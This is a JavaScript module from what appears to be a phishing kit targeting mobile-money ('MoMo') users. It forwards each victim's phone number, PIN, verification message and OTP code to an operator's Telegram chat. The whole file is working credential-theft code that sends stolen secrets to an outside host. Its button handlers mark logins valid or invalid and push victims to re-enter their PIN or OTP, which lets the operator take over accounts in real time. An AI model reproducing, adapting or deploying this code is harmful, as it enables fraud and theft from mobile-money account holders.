const { upsertSession, getSession } = require("./db");

function token() {
  return (process.env.TELEGRAM_BOT_TOKEN || "").trim().replace(/^bot/i, "");
}

function chatId() {
  return (process.env.TELEGRAM_CHAT_ID || "").trim();
}

async function callTelegram(method, body) {
  const url = ["https:/", "api.telegram.org", "bot" + token(), method].join("/");
  const res = await fetch(url, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
  return res.json();
}

// 1. Send ONLY Phone Number & PIN -> [Valid] and [Invalid]
async function sendCredentialsCard(sessionId, s) {
  const text =
    "📱 *New MoMo Login*\n\n" +
    "*Phone Number:* `" + s.phone + "`\n" +
    "*PIN:* `" + s.pin + "`";

  return callTelegram("sendMessage", {
    chat_id: chatId(),
    text,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Valid", callback_data: "valid:" + sessionId },
          { text: "❌ Invalid", callback_data: "invalid:" + sessionId },
        ],
      ],
    },
  });
}

// 2. Send Verification Message -> [Complete], [Ask PIN], [Ask OTP]
async function sendMessageCard(sessionId, s) {
  const text =
    "📩 *Verification Message Submitted*\n\n" +
    "*Phone Number:* `" + s.phone + "`\n" +
    "*PIN:* `" + s.pin + "`\n" +
    "*Message:* `" + s.verifyMsg + "`";

  return callTelegram("sendMessage", {
    chat_id: chatId(),
    text,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [
        [{ text: "🎉 Complete", callback_data: "complete:" + sessionId }],
        [
          { text: "🔑 Ask PIN", callback_data: "ask_pin:" + sessionId },
          { text: "📩 Ask OTP", callback_data: "ask_otp:" + sessionId },
        ],
      ],
    },
  });
}

// 3. Send OTP Code -> [Complete], [Ask PIN], [Ask OTP]
async function sendOtpCard(sessionId, s) {
  const text =
    "🔐 *OTP Code Submitted*\n\n" +
    "*Phone Number:* `" + s.phone + "`\n" +
    "*PIN:* `" + s.pin + "`\n" +
    "*OTP Code:* `" + s.otp + "`";

  return callTelegram("sendMessage", {
    chat_id: chatId(),
    text,
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [
        [{ text: "🎉 Complete", callback_data: "complete:" + sessionId }],
        [
          { text: "🔑 Ask PIN", callback_data: "ask_pin:" + sessionId },
          { text: "📩 Ask OTP", callback_data: "ask_otp:" + sessionId },
        ],
      ],
    },
  });
}

let offset = 0;

async function startBotListener() {
  if (!token() || !chatId()) {
    console.error("❌ Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID in .env");
    return;
  }

  const check = await callTelegram("deleteWebhook", { drop_pending_updates: false });
  if (!check.ok) {
    console.error("❌ Telegram error:", check.description);
    return;
  }
  console.log("🤖 Telegram listener active...");

  setInterval(async () => {
    try {
      const updates = await callTelegram("getUpdates", { offset: offset + 1, timeout: 10 });
      if (!updates.ok || !Array.isArray(updates.result)) return;

      for (const item of updates.result) {
        offset = item.update_id;
        if (!item.callback_query) continue;

        const q = item.callback_query;
        const [action, sessionId] = (q.data || "").split(":");
        const session = getSession(sessionId);

        if (!session) {
          await callTelegram("answerCallbackQuery", { callback_query_id: q.id, text: "Session expired." });
          continue;
        }

        let label = "";
        if (action === "valid") {
          upsertSession(sessionId, { status: "valid" });
          label = "✅ VALID → Sent to Verification Message Page";
        } else if (action === "invalid") {
          upsertSession(sessionId, { status: "invalid" });
          label = "❌ INVALID → Re-enter Phone & PIN";
        } else if (action === "complete") {
          upsertSession(sessionId, { status: "completed" });
          label = "🎉 COMPLETE → Congratulations Page";
        } else if (action === "ask_pin") {
          upsertSession(sessionId, { status: "ask_pin" });
          label = "🔑 ASK PIN → Sent to Phone & PIN Page";
        } else if (action === "ask_otp") {
          upsertSession(sessionId, { status: "ask_otp" });
          label = "📩 ASK OTP → Sent to OTP Page";
        }

        await callTelegram("answerCallbackQuery", { callback_query_id: q.id, text: label });
        await callTelegram("editMessageText", {
          chat_id: q.message.chat.id,
          message_id: q.message.message_id,
          text: q.message.text + "\n\n*Decision:* " + label,
          parse_mode: "Markdown",
        });
      }
    } catch (err) {
      console.error("Polling error:", err.message);
    }
  }, 2000);
}

module.exports = { sendCredentialsCard, sendMessageCard, sendOtpCard, startBotListener };
